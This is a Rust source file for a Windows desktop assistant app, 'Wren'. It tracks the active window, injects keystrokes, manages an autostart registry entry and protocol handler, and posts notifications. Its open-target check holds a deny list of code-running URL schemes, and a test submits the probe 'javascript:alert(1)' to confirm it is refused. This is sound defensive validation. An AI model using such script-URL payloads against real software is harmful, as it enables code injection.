                                                                                               
                                                              
use serde::Serialize;
use std::os::windows::ffi::OsStrExt;
use windows::core::{HSTRING, PCWSTR, PWSTR};
use windows::Win32::System::Com::{CoInitializeEx, COINIT_APARTMENTTHREADED};
use windows::Win32::Foundation::{CloseHandle, HWND, LPARAM};
use windows::Win32::System::Threading::{OpenProcess, QueryFullProcessImageNameW, PROCESS_NAME_WIN32, PROCESS_QUERY_LIMITED_INFORMATION};
use windows::Win32::UI::Input::KeyboardAndMouse::*;
use windows::Win32::UI::Shell::ShellExecuteW;
use windows::Win32::UI::WindowsAndMessaging::{GetForegroundWindow, GetWindowTextW, GetWindowThreadProcessId, SW_SHOWNORMAL};

#[derive(Serialize, Clone, Default)]
pub struct ActiveWindow {
    pub title: String,
    pub process: String,
    pub exe: String,
    pub hwnd: isize,
}

pub fn active_window() -> ActiveWindow {
    unsafe {
        let hwnd: HWND = GetForegroundWindow();
        if hwnd.0.is_null() {
            return ActiveWindow::default();
        }
        let mut buf = [0u16; 512];
        let n = GetWindowTextW(hwnd, &mut buf);
        let title = String::from_utf16_lossy(&buf[..n.max(0) as usize]);
        let mut pid = 0u32;
        GetWindowThreadProcessId(hwnd, Some(&mut pid));
        let mut exe = String::new();
        if let Ok(h) = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, pid) {
            let mut path = [0u16; 1024];
            let mut len = path.len() as u32;
            if QueryFullProcessImageNameW(h, PROCESS_NAME_WIN32, PWSTR(path.as_mut_ptr()), &mut len).is_ok() {
                exe = String::from_utf16_lossy(&path[..len as usize]);
            }
            let _ = CloseHandle(h);
        }
        let process = std::path::Path::new(&exe)
            .file_stem()
            .map(|s| s.to_string_lossy().into_owned())
            .unwrap_or_default();
        ActiveWindow { title, process, exe, hwnd: hwnd.0 as isize }
    }
}

                                                                                          
                                                                                             
                                                                                               
const CODE_SCHEMES: [&str; 6] = ["javascript", "vbscript", "data", "jscript", "livescript", "mocha"];

                                                                   
   
                                                                                                 
                                                                                                 
                       
pub fn check_open_target(target: &str) -> Result<(), String> {
    let t = target.trim();
    if t.is_empty() {
        return Err("there was nothing to open".into());
    }
    if t.contains('\0') || t.contains('\n') || t.contains('\r') {
        return Err("that target contains a control character, so it was not opened".into());
    }
                                                                                             
                                                                          
    if let Some((head, _)) = t.split_once(':') {
        let scheme = head.to_ascii_lowercase();
        let is_scheme = scheme.len() > 1 && scheme.chars().all(|c| c.is_ascii_alphanumeric() || c == '+' || c == '-' || c == '.');
        if is_scheme && CODE_SCHEMES.contains(&scheme.as_str()) {
            return Err(format!("{scheme}: URLs run code rather than naming something to open, so that was refused"));
        }
    }
    Ok(())
}

                                                                                           
                                                                                              
                                                             
   
                                                                                   
                                                                                              
                                                                        
                                                                                              
                                                                                                   
   
                                                                                           
                                                                             
                                                                            
pub fn path_kind(target: &str) -> &'static str {
    let t = target.trim().trim_matches('"').trim();
    let b = t.as_bytes();
    let local = b.len() > 2 && b[0].is_ascii_alphabetic() && b[1] == b':' && (b[2] == b'\\' || b[2] == b'/');
    if !local || t.contains('\0') {
        return "other";
    }
    match std::fs::metadata(t) {
        Ok(m) if m.is_dir() => {
            if shadowed_by_a_program(t) {
                "shadowed"
            } else {
                "folder"
            }
        }
        Ok(_) => "file",
        Err(_) => "missing",
    }
}

                                                                                             
                                            
const COMPLETED: [&str; 13] = ["com", "exe", "bat", "cmd", "lnk", "pif", "vbs", "vbe", "js", "jse", "wsf", "wsh", "msc"];

                                                                                           
                                                                  
fn shadowed_by_a_program(folder: &str) -> bool {
    let name = folder.trim_end_matches(['\\', '/', '.', ' ']);
    if name.len() <= 2 {
        return false;
    }
    COMPLETED.iter().any(|ext| std::path::Path::new(&format!("{name}.{ext}")).is_file())
}

#[cfg(test)]
mod path_kind_tests {
    use super::path_kind;

    #[test]
    fn a_folder_a_file_and_a_name_the_shell_would_complete_are_told_apart() {
        let dir = std::env::temp_dir();
        assert_eq!(path_kind(&dir.to_string_lossy()), "folder");
        assert_eq!(path_kind(&format!("\"{}\"", dir.to_string_lossy())), "folder", "wrapping quotes are not part of the path");
        let exe = std::env::current_exe().expect("the test binary has a path");
        assert_eq!(path_kind(&exe.to_string_lossy()), "file");
                                                                                                     
        let bare = exe.with_extension("");
        assert_eq!(path_kind(&bare.to_string_lossy()), "missing");
    }

    #[test]
    fn a_drive_root_is_a_folder() {
        let temp = std::env::temp_dir().to_string_lossy().to_string();
        let root = &temp[..3];
        assert_eq!(path_kind(root), "folder", "{root:?}");
        assert_eq!(path_kind(&root.replace('\\', "/")), "folder");
    }

    #[test]
    fn a_folder_with_a_program_of_its_name_beside_it_is_not_a_plain_folder() {
        let base = std::env::temp_dir().join(format!("wren-path-kind-{}", std::process::id()));
        let folder = base.join("tool");
        std::fs::create_dir_all(&folder).expect("the test folder is made");
        let plain = folder.to_string_lossy().to_string();
        assert_eq!(path_kind(&plain), "folder");
        for ext in ["exe", "cmd", "lnk"] {
            let beside = base.join(format!("tool.{ext}"));
            std::fs::write(&beside, b"x").expect("the file beside it is written");
            assert_eq!(path_kind(&plain), "shadowed", "tool.{ext} sits beside the folder");
            assert_eq!(path_kind(&format!("{plain}\\")), "shadowed", "a trailing separator does not hide it");
            std::fs::remove_file(&beside).expect("the file beside it is removed");
        }
                                                                               
        let doc = base.join("tool.txt");
        std::fs::write(&doc, b"x").expect("the document is written");
        assert_eq!(path_kind(&plain), "folder");
        std::fs::remove_file(&doc).expect("the document is removed");
        std::fs::remove_dir(&folder).expect("the test folder is removed");
        std::fs::remove_dir(&base).expect("the test base is removed");
    }

    #[test]
    fn a_share_a_device_and_a_relative_name_are_never_looked_up() {
        for other in [r"\\localhost\C$\Windows", "//localhost/C$/Windows", r"\\.\C:\Windows", r"\\?\C:\Windows", "Windows", "C:Windows", "", "https://example.com"] {
            assert_eq!(path_kind(other), "other", "{other:?}");
        }
    }
}

#[cfg(test)]
mod open_target_tests {
    use super::check_open_target;

                                                                                            
       
                                                                                                 
                                                                                 
    #[test]
    fn a_folder_is_a_valid_thing_to_open() {
        let dir = std::env::temp_dir().join("wren-open-check");
        assert!(check_open_target(&dir.display().to_string()).is_ok(), "a plain folder path must be accepted");
        assert!(check_open_target(r"C:\Users").is_ok(), "a drive-letter folder must not be mistaken for a URL scheme");
        assert!(check_open_target("https://example.com").is_ok(), "an ordinary URL still opens");
        assert!(check_open_target("").is_err(), "nothing to open is still an error");
        assert!(check_open_target("javascript:alert(1)").is_err(), "a scheme that runs code is still refused");
    }
}

pub fn shell_open(target: &str, args: Option<&str>) -> Result<(), String> {
    unsafe {
        let t = HSTRING::from(target);
        let a = args.map(HSTRING::from);
        let r = ShellExecuteW(
            None,
            &HSTRING::from("open"),
            &t,
            a.as_ref().map(|s| PCWSTR(s.as_ptr())).unwrap_or(PCWSTR::null()),
            PCWSTR::null(),
            SW_SHOWNORMAL,
        );
        if r.0 as isize <= 32 {
            return Err(format!("could not open {target} (code {})", r.0 as isize));
        }
    }
    Ok(())
}

                                                                                     
                                                                                                
pub const INJECT_TAG: usize = 0x4454_4831;          

fn key_input(vk: VIRTUAL_KEY, up: bool) -> INPUT {
    INPUT {
        r#type: INPUT_KEYBOARD,
        Anonymous: INPUT_0 {
            ki: KEYBDINPUT {
                wVk: vk,
                dwFlags: if up { KEYEVENTF_KEYUP } else { KEYBD_EVENT_FLAGS(0) },
                dwExtraInfo: INJECT_TAG,
                ..Default::default()
            },
        },
    }
}

fn tap(vk: VIRTUAL_KEY) {
    unsafe {
        SendInput(&[key_input(vk, false), key_input(vk, true)], std::mem::size_of::<INPUT>() as i32);
    }
}

                                                                                             
                                                                       
pub fn mask_start_menu() {
    const VK_RESERVED: VIRTUAL_KEY = VIRTUAL_KEY(0xFF);
    unsafe {
        SendInput(&[key_input(VK_RESERVED, false), key_input(VK_RESERVED, true)], std::mem::size_of::<INPUT>() as i32);
    }
}

                                                                          
pub fn media_key(name: &str, times: u32) -> Result<(), String> {
    let vk = match name {
        "play_pause" => VK_MEDIA_PLAY_PAUSE,
        "next" => VK_MEDIA_NEXT_TRACK,
        "previous" => VK_MEDIA_PREV_TRACK,
        "stop" => VK_MEDIA_STOP,
        "volume_up" => VK_VOLUME_UP,
        "volume_down" => VK_VOLUME_DOWN,
        "mute" => VK_VOLUME_MUTE,
        _ => return Err(format!("unknown media key {name}")),
    };
    for _ in 0..times.clamp(1, 50) {
        tap(vk);
    }
    Ok(())
}

                                                                                     
pub fn paste() {
    let mk = key_input;
    unsafe {
                                                                               
        SendInput(
            &[
                mk(VK_MENU, true),
                mk(VK_SHIFT, true),
                mk(VK_LWIN, true),
                mk(VK_CONTROL, false),
                mk(VIRTUAL_KEY(b'V' as u16), false),
                mk(VIRTUAL_KEY(b'V' as u16), true),
                mk(VK_CONTROL, true),
            ],
            std::mem::size_of::<INPUT>() as i32,
        );
    }
}

pub fn lock_pc() -> Result<(), String> {
    std::process::Command::new("rundll32.exe")
        .args(["user32.dll,LockWorkStation"])
        .spawn()
        .map(|_| ())
        .map_err(|e| e.to_string())
}

                                                                                         
   
                                                                                              
                                                                                                
                                                                                         
                                       
pub fn is_installed_build() -> bool {
    let Ok(exe) = std::env::current_exe() else { return false };
    let parts: Vec<String> = exe
        .components()
        .map(|c| c.as_os_str().to_string_lossy().to_ascii_lowercase())
        .collect();
    !parts.windows(2).any(|w| w[0] == "target" && (w[1] == "debug" || w[1] == "release"))
}

                                                                                      
                                                                                               
                                                 
#[allow(dead_code)]
pub fn autostart_entry() -> Option<String> {
    use windows::Win32::System::Registry::*;
    unsafe {
        let mut key = HKEY::default();
        let sub = HSTRING::from("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
        if RegOpenKeyExW(HKEY_CURRENT_USER, &sub, None, KEY_QUERY_VALUE, &mut key).is_err() {
            return None;
        }
        let name = HSTRING::from("Wren");
        let mut kind = REG_VALUE_TYPE::default();
        let mut len = 0u32;
        let present = RegQueryValueExW(key, &name, None, Some(&mut kind), None, Some(&mut len)).is_ok();
        let mut out = None;
        if present && len > 0 {
            let mut buf = vec![0u8; len as usize];
            if RegQueryValueExW(key, &name, None, Some(&mut kind), Some(buf.as_mut_ptr()), Some(&mut len)).is_ok() {
                let wide: Vec<u16> = buf
                    .chunks_exact(2)
                    .map(|c| u16::from_le_bytes([c[0], c[1]]))
                    .take_while(|c| *c != 0)
                    .collect();
                out = Some(String::from_utf16_lossy(&wide));
            }
        }
        let _ = RegCloseKey(key);
        out
    }
}

pub fn set_autostart(enable: bool) -> Result<(), String> {
    use windows::Win32::System::Registry::*;
    let exe = std::env::current_exe().map_err(|e| e.to_string())?;
                                                                                               
                                         
    if enable && !is_installed_build() {
        return Err(format!(
            "not registering a development build to start with Windows: {}",
            exe.display()
        ));
    }
    let value = format!("\"{}\" --autostart", exe.display());
    unsafe {
        let mut key = HKEY::default();
        let sub = HSTRING::from("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
        RegOpenKeyExW(HKEY_CURRENT_USER, &sub, None, KEY_SET_VALUE, &mut key).ok().map_err(|e| e.to_string())?;
        let name = HSTRING::from("Wren");
        let r = if enable {
            let wide: Vec<u16> = value.encode_utf16().chain(std::iter::once(0)).collect();
            let bytes = std::slice::from_raw_parts(wide.as_ptr() as *const u8, wide.len() * 2);
            RegSetValueExW(key, &name, None, REG_SZ, Some(bytes))
        } else {
            RegDeleteValueW(key, &name)
        };
        let _ = RegCloseKey(key);
        if enable {
            r.ok().map_err(|e| e.to_string())?;
        }
    }
    Ok(())
}

                                                      
pub fn foreground_window() -> Option<isize> {
    let h = unsafe { GetForegroundWindow() };
    (!h.0.is_null()).then(|| h.0 as isize)
}

                                                                                                                                                                                










pub fn window_is_ours(hwnd: isize) -> bool {
    if hwnd == 0 {
        return false;
    }
    unsafe {
        use windows::Win32::System::Threading::GetCurrentProcessId;
        use windows::Win32::UI::WindowsAndMessaging::{GetAncestor, GA_ROOT};
        let pid = |h: isize| {
            let mut owner = 0u32;
            GetWindowThreadProcessId(HWND(h as *mut _), Some(&mut owner));
            owner
        };
        let root = GetAncestor(HWND(hwnd as *mut _), GA_ROOT).0 as isize;
        owned_by(hwnd, root, pid, GetCurrentProcessId())
    }
}

                                                                                             
pub fn root_window(hwnd: isize) -> isize {
    if hwnd == 0 {
        return 0;
    }
    use windows::Win32::UI::WindowsAndMessaging::{GetAncestor, GA_ROOT};
    let r = unsafe { GetAncestor(HWND(hwnd as *mut _), GA_ROOT) }.0 as isize;
    if r == 0 {
        hwnd
    } else {
        r
    }
}

                                                                                                 
                                                                                              
                                          
fn owned_by(hwnd: isize, root: isize, pid: impl Fn(isize) -> u32, me: u32) -> bool {
    let mine = |h: isize| h != 0 && {
        let p = pid(h);
        p != 0 && p == me
    };
    mine(hwnd) || (root != hwnd && mine(root))
}

#[cfg(test)]
mod ownership_tests {
    use super::owned_by;

                                                                                             
                                                                                          
    #[test]
    fn a_webview_child_under_our_window_is_ours() {
        let pid = |h: isize| match h {
            0x1b05b2 => 7,
            0x124015a => 99,
            0x280872 => 42,
            _ => 0,
        };
        assert!(owned_by(0x124015a, 0x1b05b2, pid, 7), "our overlay's render widget is ours");
        assert!(owned_by(0x1b05b2, 0x1b05b2, pid, 7), "the overlay itself is ours");
        assert!(!owned_by(0x280872, 0x280872, pid, 7), "Edge is not ours");
        assert!(!owned_by(0x280872, 0, pid, 7), "a window whose root cannot be read is judged on its own");
        assert!(!owned_by(0x124015a, 0x280872, pid, 7), "a webview child inside somebody else's window is not ours");
        assert!(!owned_by(0, 0, pid, 0), "a null handle is nobody's, even against a zero pid");
    }
}

                                                                              
   
                                                                                            
                                                                                                
                                                
pub fn window_is_usable(hwnd: isize) -> bool {
    use windows::Win32::UI::WindowsAndMessaging::{IsIconic, IsWindow, IsWindowVisible};
    if hwnd == 0 {
        return false;
    }
    let h = HWND(hwnd as *mut _);
    unsafe { IsWindow(Some(h)).as_bool() && IsWindowVisible(h).as_bool() && !IsIconic(h).as_bool() }
}

                                                                                                
                                                     
   
                                                                                                 
                                                                                              
                                                                                            
                                          
   
                                                                                                
                                                                                            
                                        
pub fn next_foreground_candidate() -> Option<isize> {
    use windows::Win32::UI::WindowsAndMessaging::{
        EnumWindows, GetWindow, GetWindowLongW, GetWindowTextLengthW, IsIconic, IsWindowVisible, GWL_EXSTYLE, GW_OWNER, WS_EX_TOOLWINDOW,
    };
    struct Found(Option<isize>);
    unsafe extern "system" fn visit(h: HWND, data: LPARAM) -> windows::core::BOOL {
        let found = &mut *(data.0 as *mut Found);
        if found.0.is_some() {
            return false.into();
        }
        if !IsWindowVisible(h).as_bool() || IsIconic(h).as_bool() {
            return true.into();
        }
                                                                                       
        if !GetWindow(h, GW_OWNER).map(|o| o.0.is_null()).unwrap_or(true) {
            return true.into();
        }
        if (GetWindowLongW(h, GWL_EXSTYLE) as u32 & WS_EX_TOOLWINDOW.0) != 0 {
            return true.into();
        }
        if GetWindowTextLengthW(h) == 0 {
            return true.into();
        }
        let hwnd = h.0 as isize;
        if window_is_ours(hwnd) {
            return true.into();
        }
        found.0 = Some(hwnd);
        false.into()
    }
    let mut found = Found(None);
    unsafe {
        let _ = EnumWindows(Some(visit), LPARAM(&mut found as *mut Found as isize));
    }
    found.0
}

                                                      
   
                                                                                      
                                                                                                
                                                                                             
                           
pub fn restore_foreground(hwnd: isize) {
    use windows::Win32::System::Threading::{AttachThreadInput, GetCurrentThreadId};
    use windows::Win32::UI::Input::KeyboardAndMouse::SetFocus;
    use windows::Win32::UI::WindowsAndMessaging::{IsWindow, SetForegroundWindow, ShowWindow, SW_SHOW};
    let target = HWND(hwnd as *mut _);
    unsafe {
        if !IsWindow(Some(target)).as_bool() {
            return;
        }
        let me = GetCurrentThreadId();
        let fg = GetForegroundWindow();
        let owner = GetWindowThreadProcessId(fg, None);
        let attached = owner != 0 && owner != me && AttachThreadInput(me, owner, true).as_bool();
        let _ = ShowWindow(target, SW_SHOW);
        let _ = SetForegroundWindow(target);
        let _ = SetFocus(Some(target));
        if attached {
            let _ = AttachThreadInput(me, owner, false);
        }
    }
}

                                     

#[derive(Default, Clone, Copy)]
pub struct TreeMetrics {
                                                            
    pub private_bytes: u64,
                                              
    pub working_bytes: u64,
                                                                                     
                                                                                    
    pub private_working_bytes: u64,
    pub processes: u32,
    pub threads: u32,
}

                                                                                       
                                                                       
pub fn process_tree_metrics() -> TreeMetrics {
    use windows::Win32::System::Diagnostics::ToolHelp::*;
    use windows::Win32::System::ProcessStatus::{GetProcessMemoryInfo, PROCESS_MEMORY_COUNTERS, PROCESS_MEMORY_COUNTERS_EX, PROCESS_MEMORY_COUNTERS_EX2};
    let mut out = TreeMetrics::default();
    let me = std::process::id();
    unsafe {
        let Ok(snap) = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) else { return out };
        let mut e = PROCESSENTRY32W { dwSize: std::mem::size_of::<PROCESSENTRY32W>() as u32, ..Default::default() };
        let mut all: Vec<(u32, u32, u32)> = Vec::new();                        
        if Process32FirstW(snap, &mut e).is_ok() {
            loop {
                all.push((e.th32ProcessID, e.th32ParentProcessID, e.cntThreads));
                if Process32NextW(snap, &mut e).is_err() {
                    break;
                }
            }
        }
        let _ = CloseHandle(snap);
                                                                        
          
                                                                                             
                                                                                           
                                                                                              
                                                                                            
                                                                          
        let mut started: std::collections::HashMap<u32, u64> = std::collections::HashMap::new();
        let mut created_at = |pid: u32| -> Option<u64> {
            if let Some(v) = started.get(&pid) {
                return Some(*v);
            }
            let h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, pid).ok()?;
            let mut creation = windows::Win32::Foundation::FILETIME::default();
            let mut exit = windows::Win32::Foundation::FILETIME::default();
            let mut kernel = windows::Win32::Foundation::FILETIME::default();
            let mut user = windows::Win32::Foundation::FILETIME::default();
            let ok = windows::Win32::System::Threading::GetProcessTimes(h, &mut creation, &mut exit, &mut kernel, &mut user).is_ok();
            let _ = CloseHandle(h);
            if !ok {
                return None;
            }
            let v = ((creation.dwHighDateTime as u64) << 32) | creation.dwLowDateTime as u64;
            started.insert(pid, v);
            Some(v)
        };

        let mut mine: Vec<(u32, u32)> = vec![(me, all.iter().find(|p| p.0 == me).map(|p| p.2).unwrap_or(0))];
        let mut frontier = vec![me];
        while let Some(pid) = frontier.pop() {
            let parent_started = created_at(pid);
            for (p, parent, threads) in all.iter() {
                if *parent != pid || *p == me || mine.iter().any(|(m, _)| m == p) {
                    continue;
                }
                if let (Some(ps), Some(cs)) = (parent_started, created_at(*p)) {
                    if cs < ps {
                        continue;
                    }
                }
                mine.push((*p, *threads));
                frontier.push(*p);
            }
        }
        for (pid, threads) in mine {
            let Ok(h) = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, pid) else { continue };
                                                                                               
                                                                                               
                   
            let mut c2 = PROCESS_MEMORY_COUNTERS_EX2 { cb: std::mem::size_of::<PROCESS_MEMORY_COUNTERS_EX2>() as u32, ..Default::default() };
            let ok2 = GetProcessMemoryInfo(h, &mut c2 as *mut _ as *mut PROCESS_MEMORY_COUNTERS, c2.cb).is_ok();
            if ok2 {
                out.private_bytes += c2.PrivateUsage as u64;
                out.working_bytes += c2.WorkingSetSize as u64;
                out.private_working_bytes += c2.PrivateWorkingSetSize as u64;
                out.processes += 1;
                out.threads += threads;
            } else {
                let mut c = PROCESS_MEMORY_COUNTERS_EX::default();
                let size = std::mem::size_of::<PROCESS_MEMORY_COUNTERS_EX>() as u32;
                if GetProcessMemoryInfo(h, &mut c as *mut _ as *mut PROCESS_MEMORY_COUNTERS, size).is_ok() {
                    out.private_bytes += c.PrivateUsage as u64;
                    out.working_bytes += c.WorkingSetSize as u64;
                    out.processes += 1;
                    out.threads += threads;
                }
            }
            let _ = CloseHandle(h);
        }
    }
    out
}

                                         

fn reg_write_str(root: windows::Win32::System::Registry::HKEY, sub: &str, name: Option<&str>, value: &str) -> Result<(), String> {
    use windows::Win32::System::Registry::*;
    unsafe {
        let mut key = HKEY::default();
        RegCreateKeyExW(root, &HSTRING::from(sub), None, None, REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, None, &mut key, None)
            .ok()
            .map_err(|e| e.to_string())?;
        let wide: Vec<u16> = value.encode_utf16().chain(std::iter::once(0)).collect();
        let bytes = std::slice::from_raw_parts(wide.as_ptr() as *const u8, wide.len() * 2);
        let n = name.map(HSTRING::from);
        let r = RegSetValueExW(key, n.as_ref().map(|h| PCWSTR(h.as_ptr())).unwrap_or(PCWSTR::null()), None, REG_SZ, Some(bytes));
        let _ = RegCloseKey(key);
        r.ok().map_err(|e| e.to_string())
    }
}

                                                                         
pub const AUMID: &str = "app.wren.desktop";
                                                                                               
                                                             
const POWERSHELL_AUMID: &str = "{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}\\WindowsPowerShell\\v1.0\\powershell.exe";

                                                                                            
                                                                                       
pub fn register_shell_integration() {
    let exe = match std::env::current_exe() {
        Ok(e) => e.display().to_string(),
        Err(_) => return,
    };
                                                                                              
                                                                                            
    if !start_menu_shortcut().exists() {
        if let Err(e) = create_start_menu_shortcut() {
            eprintln!("could not create the Start menu shortcut: {e}");
        }
    }
    use windows::Win32::System::Registry::HKEY_CURRENT_USER;
    let _ = reg_write_str(HKEY_CURRENT_USER, "Software\\Classes\\wren", None, "URL:Wren");
    let _ = reg_write_str(HKEY_CURRENT_USER, "Software\\Classes\\wren", Some("URL Protocol"), "");
    let _ = reg_write_str(HKEY_CURRENT_USER, "Software\\Classes\\wren\\DefaultIcon", None, &format!("\"{exe}\",0"));
    let _ = reg_write_str(HKEY_CURRENT_USER, "Software\\Classes\\wren\\shell\\open\\command", None, &format!("\"{exe}\" \"%1\""));
    let key = format!("Software\\Classes\\AppUserModelId\\{AUMID}");
    let _ = reg_write_str(HKEY_CURRENT_USER, &key, Some("DisplayName"), "Wren");
    let _ = reg_write_str(HKEY_CURRENT_USER, &key, Some("IconUri"), &exe);
}

                                                                      
   
                                                                                           
                                                                                              
                                                                          
pub fn claim_app_id() {
    unsafe {
        if let Err(e) = windows::Win32::UI::Shell::SetCurrentProcessExplicitAppUserModelID(&HSTRING::from(AUMID)) {
            eprintln!("could not claim the app id: {e}");
        }
    }
}

                                                                  
pub fn start_menu_shortcut() -> std::path::PathBuf {
    let base = std::env::var_os("APPDATA").map(std::path::PathBuf::from).unwrap_or_default();
    base.join("Microsoft\\Windows\\Start Menu\\Programs\\Wren.lnk")
}

                                                                
   
                                                                                           
                                                                   
                                                                                            
                                                                                        
pub fn create_start_menu_shortcut() -> Result<(), String> {
    use windows::core::{Interface, GUID, PCWSTR, PWSTR};
    use windows::Win32::Foundation::PROPERTYKEY;
    use windows::Win32::System::Com::StructuredStorage::PROPVARIANT;
    use windows::Win32::System::Com::{CoCreateInstance, CoTaskMemAlloc, IPersistFile, CLSCTX_INPROC_SERVER};
    use windows::Win32::System::Variant::VT_LPWSTR;
    use windows::Win32::UI::Shell::PropertiesSystem::IPropertyStore;
    use windows::Win32::UI::Shell::{IShellLinkW, ShellLink};

                                                                                               
    const PKEY_APP_USER_MODEL_ID: PROPERTYKEY = PROPERTYKEY {
        fmtid: GUID::from_u128(0x9F4C2855_9F79_4B39_A8D0_E1D42DE1D5F3),
        pid: 5,
    };

    let exe = std::env::current_exe().map_err(|e| e.to_string())?;
    let link_path = start_menu_shortcut();
    if let Some(parent) = link_path.parent() {
        let _ = std::fs::create_dir_all(parent);
    }
    unsafe {
        let _ = CoInitializeEx(None, COINIT_APARTMENTTHREADED);
        let link: IShellLinkW = CoCreateInstance(&ShellLink, None, CLSCTX_INPROC_SERVER).map_err(|e| e.to_string())?;
        link.SetPath(&HSTRING::from(exe.as_os_str())).map_err(|e| e.to_string())?;
        link.SetIconLocation(&HSTRING::from(exe.as_os_str()), 0).map_err(|e| e.to_string())?;
        link.SetDescription(&HSTRING::from("A calm AI companion beside your cursor"))
            .map_err(|e| e.to_string())?;
        if let Some(dir) = exe.parent() {
            let _ = link.SetWorkingDirectory(&HSTRING::from(dir.as_os_str()));
        }

                                                                                              
                                                                            
        let store: IPropertyStore = link.cast().map_err(|e| e.to_string())?;
        let wide: Vec<u16> = AUMID.encode_utf16().chain(std::iter::once(0)).collect();
        let bytes = wide.len() * 2;
        let mem = CoTaskMemAlloc(bytes) as *mut u16;
        if mem.is_null() {
            return Err("could not allocate the app id string".into());
        }
        std::ptr::copy_nonoverlapping(wide.as_ptr(), mem, wide.len());
        let mut pv = PROPVARIANT::default();
        {
            let inner = &mut pv.Anonymous.Anonymous;
            inner.vt = VT_LPWSTR;
            inner.Anonymous.pwszVal = PWSTR(mem);
        }
        store.SetValue(&PKEY_APP_USER_MODEL_ID, &pv).map_err(|e| e.to_string())?;
        store.Commit().map_err(|e| e.to_string())?;

        let file: IPersistFile = link.cast().map_err(|e| e.to_string())?;
        let wide_path: Vec<u16> = link_path.as_os_str().encode_wide().chain(std::iter::once(0)).collect();
        file.Save(PCWSTR(wide_path.as_ptr()), true).map_err(|e| e.to_string())?;
    }
    Ok(())
}

                                                                                             
                                                                               
pub fn remove_shell_integration() {
    use windows::Win32::System::Registry::*;
    let _ = std::fs::remove_file(start_menu_shortcut());
    let _ = set_autostart(false);
    unsafe {
        for key in [
            format!("Software\\Classes\\AppUserModelId\\{AUMID}"),
            "Software\\Classes\\wren\\shell\\open\\command".into(),
            "Software\\Classes\\wren\\shell\\open".into(),
            "Software\\Classes\\wren\\shell".into(),
            "Software\\Classes\\wren\\DefaultIcon".into(),
            "Software\\Classes\\wren".into(),
        ] {
            let _ = RegDeleteKeyW(HKEY_CURRENT_USER, &HSTRING::from(key.as_str()));
        }
    }
}

fn xml_escape(s: &str) -> String {
    s.replace('&', "&amp;").replace('<', "&lt;").replace('>', "&gt;").replace('"', "&quot;")
}

                                                                                             
const TOAST_GROUP: &str = "wren";
                                                                                              
                                                                                   
const TOAST_EXPIRY_MINUTES: i64 = 10;

                                                                                     
fn expiry_ticks(minutes: i64) -> i64 {
    let unix = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);
    (unix + minutes * 60 + 11_644_473_600) * 10_000_000
}

                                                                                        
   
                                                                                         
                                                                                    
pub fn clear_our_toasts() {
    use windows::UI::Notifications::ToastNotificationManager;
    unsafe {
        let _ = CoInitializeEx(None, COINIT_APARTMENTTHREADED);
    }
    match ToastNotificationManager::History() {
                                                                                  
        Ok(history) => match history.ClearWithId(&HSTRING::from(AUMID)) {
            Ok(()) => crate::log::info("toast", "took back every notification this app posted"),
            Err(e) => crate::log::error("toast", format!("could not clear our notifications: {e}")),
        },
        Err(e) => crate::log::error("toast", format!("no notification history available: {e}")),
    }
}

                                                                                  
                                                                                               
                                                                                               
                        
   
                                                
                                                                                            
                                                                                              
                                                                                             
                                                                                            
                                                                          
                                                                                              
   
                                                                                                 
                                                                       
pub fn toast(title: &str, body: &str, actions: &[(&str, &str)]) {
    toast_tagged(title, body, actions, "wren-note");
}

                                                                                                                                                                   








pub fn toast_tagged(title: &str, body: &str, actions: &[(&str, &str)], tag: &str) {
    if !crate::settings::read_bool("notifications.toasts", true) {
        crate::log::info("toast", format!("not shown, notifications.toasts is off: {}", title.chars().take(60).collect::<String>()));
        return;
    }
    use windows::Data::Xml::Dom::XmlDocument;
    use windows::UI::Notifications::{ToastNotification, ToastNotificationManager};
    let buttons: String = actions
        .iter()
        .map(|(label, link)| format!("<action content=\"{}\" activationType=\"protocol\" arguments=\"{}\"/>", xml_escape(label), xml_escape(link)))
        .collect();
    let xml = format!(
        "<toast launch=\"wren://open\" activationType=\"protocol\"><visual><binding template=\"ToastGeneric\"><text>{}</text><text>{}</text></binding></visual>{}</toast>",
        xml_escape(title),
        xml_escape(body),
        if buttons.is_empty() { String::new() } else { format!("<actions>{buttons}</actions>") }
    );
    debug_assert!(!xml.contains("scenario="), "a sticky toast scenario must never be posted");
    let send = |app_id: &str| -> windows::core::Result<()> {
        use windows::core::Interface;
        use windows::Foundation::{DateTime, IReference, PropertyValue};
        let doc = XmlDocument::new()?;
        doc.LoadXml(&HSTRING::from(xml.as_str()))?;
        let note = ToastNotification::CreateToastNotification(&doc)?;
        note.SetTag(&HSTRING::from(tag))?;
        note.SetGroup(&HSTRING::from(TOAST_GROUP))?;
                                                                                  
        let when = PropertyValue::CreateDateTime(DateTime { UniversalTime: expiry_ticks(TOAST_EXPIRY_MINUTES) })?;
        note.SetExpirationTime(&when.cast::<IReference<DateTime>>()?)?;
        ToastNotificationManager::CreateToastNotifierWithId(&HSTRING::from(app_id))?.Show(&note)
    };
    if let Err(e) = send(AUMID) {
        if let Err(e2) = send(POWERSHELL_AUMID) {
            eprintln!("toast failed: {e} / fallback: {e2}");
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

                                                                                               
                                                                                        
    #[test]
    fn a_development_build_never_writes_the_run_key() {
        let exe = std::env::current_exe().expect("current exe");
        assert!(
            !is_installed_build(),
            "the test binary at {} should not count as an installed build",
            exe.display()
        );

        let before = autostart_entry();
        let result = set_autostart(true);
        let after = autostart_entry();

        assert!(result.is_err(), "turning autostart on from a build directory must be refused");
        assert_eq!(before, after, "the Run key must be untouched by a refused autostart");
        if let Some(v) = after {
            assert!(
                !v.to_ascii_lowercase().contains(r"\target\debug"),
                "a build-directory path reached the Run key: {v}"
            );
        }
    }

                                                                                                
    #[test]
    fn an_installed_path_is_recognised() {
        let parts: Vec<String> = std::path::Path::new(r"C:\Users\someone\AppData\Local\Wren\wren.exe")
            .components()
            .map(|c| c.as_os_str().to_string_lossy().to_ascii_lowercase())
            .collect();
        assert!(!parts.windows(2).any(|w| w[0] == "target" && (w[1] == "debug" || w[1] == "release")));
    }
}

                                                                    

                                                                                             
                                                                                                 
                                                                                         
